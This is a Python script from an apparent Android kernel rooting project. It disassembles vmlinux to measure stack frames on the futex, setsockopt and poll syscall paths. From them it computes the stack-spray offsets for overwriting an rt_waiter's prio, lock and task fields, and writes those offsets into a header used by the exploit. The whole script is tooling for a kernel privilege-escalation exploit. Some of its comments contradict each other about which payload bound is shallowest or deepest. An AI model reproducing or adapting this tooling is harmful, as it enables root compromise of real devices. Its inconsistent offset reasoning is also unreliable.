#!/usr/bin/env python3
"""Re-derive the syscall stack-frame geometry from a fresh vmlinux.

Every number in notes/CARRIER-GEOMETRY.md comes from here.  The exploit's
compile-time defaults in exploit/include/carriers.h are also written by this
script, so a kernel rebuild cannot silently leave them stale.

Usage: scripts/measure-carriers.py [--write]
"""
import re
import subprocess
import sys

ROOT = "/home/fangqiyu/projects/mate20-root"
VMLINUX = f"{ROOT}/build/kout-arm64/vmlinux"
SYSMAP = f"{ROOT}/build/System.map"
OBJDUMP = f"{ROOT}/toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-objdump"
OUT_HDR = f"{ROOT}/exploit/include/carriers.h"

# Two common prologues: "stp x29, x30, [sp, #-N]!" and "sub sp, sp, #N".
FRAME_ALT = re.compile(r"sub\s+sp, sp, #(0x[0-9a-f]+|\d+)")
FRAME = re.compile(r"stp\s+x29, x30, \[sp, #-(0x[0-9a-f]+|\d+)\]")
ADDSP = re.compile(r"add\s+x\d+, sp, #(0x[0-9a-f]+|\d+)")


def symbols():
    m = {}
    for line in open(SYSMAP, errors="replace"):
        p = line.split()
        if len(p) >= 3:
            m.setdefault(p[2], int(p[0], 16))
    return m


def disasm(start, end):
    out = subprocess.run(
        [OBJDUMP, "-d", f"--start-address={start}", f"--stop-address={end}", VMLINUX],
        capture_output=True, text=True).stdout
    return out


def frame_size(sym, addr, end):
    """Total bytes this function pushes below its caller's SP."""
    txt = disasm(addr, end)
    m = FRAME.search(txt) or FRAME_ALT.search(txt)
    if not m:
        return 0
    return int(m.group(1), 0)


def find(sym, addr, end):
    m = symbols()
    nxt = sorted(v for v in m.values() if v > addr)
    return frame_size(sym, addr, nxt[0] if nxt else end)


def resolve(name):
    m = symbols()
    cands = [v for k, v in m.items() if k == name or k.startswith(name + ".")]
    if not cands:
        raise SystemExit(f"symbol not found: {name}")
    return min(cands)


def main():
    write = "--write" in sys.argv

    # futex chain -> rt_waiter
    sy_futex = resolve("SyS_futex")
    do_futex = resolve("do_futex")
    fwrp = resolve("futex_wait_requeue_pi")

    f_sysf = find("SyS_futex", sy_futex, do_futex)
    f_dof = find("do_futex", do_futex, fwrp)
    f_fwrp = find("futex_wait_requeue_pi", fwrp, fwrp + 0x1000)

    # rt_waiter is the buffer futex_wait_requeue_pi passes to
    # rt_mutex_start_proxy_lock / task_blocks_on_rt_mutex; on this build it is
    # the sp+0x160 slot (verified against the offline run).
    # Find the real rt_waiter: it is the argument to rt_mutex_init_waiter().
    # Resolve the actual register, not "some nearby sp-relative add" -- on
    # functions built with a non-NULL abs_time, sp+0x160 is the
    # hrtimer_sleeper, and sp+0x78 is the futex_q.  Using either produces a
    # self-consistent but wrong geometry (the first cost 0xf0 bytes).
    txt = disasm(fwrp, fwrp + 0x200)
    reg2off = {}
    waiter_in_frame = None
    lines = txt.splitlines()
    for i, line in enumerate(lines):
        m = re.search(r"add\s+(x\d+), sp, #(0x[0-9a-f]+|\d+)", line)
        if m:
            reg2off[m.group(1)] = int(m.group(2), 0)
            continue
        m = re.search(r"mov\s+x0, (x\d+)", line)
        if m:
            src = m.group(1)
            # the call is the next instruction
            if i + 1 < len(lines) and "rt_mutex_init_waiter" in lines[i + 1]:
                if src in reg2off:
                    waiter_in_frame = reg2off[src]
                break
        m = re.search(r"add\s+x0, sp, #(0x[0-9a-f]+|\d+)", line)
        if m and i + 1 < len(lines) and "rt_mutex_init_waiter" in lines[i + 1]:
            waiter_in_frame = int(m.group(1), 0)
            break
    if waiter_in_frame is None:
        raise SystemExit("could not locate rt_waiter in futex_wait_requeue_pi")

    # SP inside fwrp is E - (frames above it); the waiter sits waiter_in_frame
    # ABOVE that SP, i.e. at E - (above) + waiter_in_frame.
    # The waiter lives in futex_wait_requeue_pi's frame, so its depth also
    # includes f_fwrp (the review caught this: omitting it gave E-0x110 instead
    # of the measured E-0x2d0).
    waiter_depth = (f_sysf + f_dof + f_fwrp) - waiter_in_frame

    # setsockopt chain -> MCAST copy
    sy_sock = resolve("SyS_setsockopt")
    udp_sock = resolve("udp_setsockopt")
    ip_sock = resolve("ip_setsockopt")
    do_ip = resolve("do_ip_setsockopt")

    f_syss = find("SyS_setsockopt", sy_sock, udp_sock)
    f_udp = find("udp_setsockopt", udp_sock, ip_sock)
    f_ip = find("ip_setsockopt", ip_sock, do_ip)
    f_doip = find("do_ip_setsockopt", do_ip, do_ip + 0x3000)

    # the 0x108 copy destination inside do_ip_setsockopt
    txt = disasm(do_ip, do_ip + 0x3000)
    mcast_dest = None
    lines = txt.splitlines()
    for i, line in enumerate(lines):
        if "mov\tx2, #0x108" in line or "#0x108" in line and "mov" in line:
            for back in lines[max(0, i - 4):i]:
                am = ADDSP.search(back)
                if am:
                    mcast_dest = int(am.group(1), 0)
                    break
            if mcast_dest is not None:
                break
    if mcast_dest is None:
        raise SystemExit("could not locate the MCAST 0x108 copy destination")

    chain = f_syss + f_udp + f_ip + f_doip
    # SP inside do_ip_setsockopt is E - chain; the copy target is mcast_dest
    # above it.  (Adding f_ip here double-counts the intermediate frame.)
    mcast_lo = chain - mcast_dest
    mcast_hi = mcast_lo - 0x108   # shallowest byte (closer to E)

    # poll chain
    sy_poll = resolve("SyS_poll")
    do_poll = resolve("do_sys_poll")
    f_sysp = find("SyS_poll", sy_poll, do_poll)
    f_dopoll = find("do_sys_poll", do_poll, do_poll + 0x1000)
    txt = disasm(do_poll, do_poll + 0x200)
    poll_offs = sorted({int(x, 0) for x in ADDSP.findall(txt)})
    poll_stack = 0xa8 if 0xa8 in poll_offs else (poll_offs[0] if poll_offs else 0)
    poll_lo = f_sysp + f_dopoll - poll_stack

    print(f"futex frames : SyS_futex={f_sysf:#x} do_futex={f_dof:#x} "
          f"fwrp={f_fwrp:#x} waiter@sp+{waiter_in_frame:#x}")
    # depth D means address E-D.  The waiter starts at E-waiter_depth and its
    # fields live at +0x00..+0x58, i.e. at *shallower* depths (smaller D).
    print(f"rt_waiter    : E-{waiter_depth:#x}   prio -> E-{waiter_depth-0x50:#x}")
    print()
    print(f"mcast frames : setsockopt={f_syss:#x} udp={f_udp:#x} "
          f"ip={f_ip:#x} do_ip={f_doip:#x} dest=sp+{mcast_dest:#x}")
    print(f"mcast payload: E-{mcast_lo:#x} (deepest) .. E-{mcast_hi:#x} (shallowest)")
    # The payload covers depths [mcast_hi, mcast_lo]; the waiter covers
    # [waiter_depth-0x58, waiter_depth].  ("mcast_lo" is the deepest byte, i.e.
    # the largest depth; E-mcast_lo is the lowest address of the copy.)
    reach = mcast_hi <= waiter_depth - 0x58 and waiter_depth <= mcast_lo
    print(f"  waiter inside payload? {'YES' if reach else 'NO'}")
    if reach:
        # payload index i sits at E-(mcast_lo-i); solve for the waiter fields
        # payload index i is at address E-mcast_lo+i, so
        # i = (field depth offset) = mcast_lo - waiter_depth + field_off
        print(f"  -> prio offset inside payload = {mcast_lo-waiter_depth+0x50:#x}")
        print(f"  -> lock offset inside payload = {mcast_lo-waiter_depth+0x38:#x}")
        print(f"  -> task offset inside payload = {mcast_lo-waiter_depth+0x30:#x}")
    print()
    print(f"poll frames  : SyS_poll={f_sysp:#x} do_sys_poll={f_dopoll:#x} "
          f"buf@sp+{poll_stack:#x}")
    print(f"poll payload : E-{poll_lo:#x} .. E-{poll_lo+240:#x}")
    print(f"  covers waiter? "
          f"{'YES' if poll_lo <= waiter_depth else 'NO'}")

    if write and reach:
        hdr = f"""/* GENERATED by scripts/measure-carriers.py -- do not edit.
 *
 * Syscall stack-frame geometry of THIS kernel build.  These are compiler
 * outputs, so they change on every rebuild and differ on the device; the
 * runtime self-calibration in src/geom.c is the authority.  These values are
 * only (a) the starting point for that calibration and (b) a sanity bound.
 */
#ifndef GL_CARRIERS_H
#define GL_CARRIERS_H

#define CAR_WAITER_DEPTH       {waiter_depth:#x}   /* rt_waiter below Sys_futex entry */
#define CAR_WAITER_PRIO_DEPTH  {waiter_depth-0x50:#x}

#define CAR_MCAST_CHAIN        {chain:#x}
#define CAR_MCAST_DEST         {mcast_dest:#x}
#define CAR_MCAST_PAYLOAD_LO   {mcast_lo:#x}   /* shallowest byte reached */
#define CAR_MCAST_PAYLOAD_HI   {mcast_hi:#x}   /* deepest byte reached */
#define CAR_MCAST_LEN          0x108
#define CAR_MCAST_PRIO_OFF     {mcast_lo-waiter_depth+0x50:#x}   /* payload[..] = prio */
#define CAR_MCAST_LOCK_OFF     {mcast_lo-waiter_depth+0x38:#x}
#define CAR_MCAST_TASK_OFF     {mcast_lo-waiter_depth+0x30:#x}

#define CAR_POLL_PAYLOAD_LO    {poll_lo:#x}
#define CAR_POLL_LEN           0xf0

#endif
"""
        open(OUT_HDR, "w").write(hdr)
        print(f"\nwrote {OUT_HDR}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
